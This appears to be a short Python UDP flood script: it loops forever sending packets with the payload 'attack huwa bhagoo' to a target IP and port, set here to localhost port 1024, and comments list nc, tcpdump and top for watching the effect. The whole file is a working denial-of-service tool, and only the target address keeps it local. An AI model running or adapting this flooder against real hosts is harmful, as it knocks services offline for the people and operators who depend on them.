import time
import socket 
import random 

sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM) 
payload = b'attack huwa bhagoo'

ip = '127.0.0.1' 
port = 1024 

print (f"Target IP: {ip}") 
print (f"Target Port: {port}") 

sent = 0 
while True: 
	sock.sendto(payload, (ip,port)) 
	sent = sent + 1 
	print ("Sent packet %s to %s throught port:%s"%(sent,ip,port))
	
	
## nc -ul 1024
## sudo tcpdump -i lo udp
## top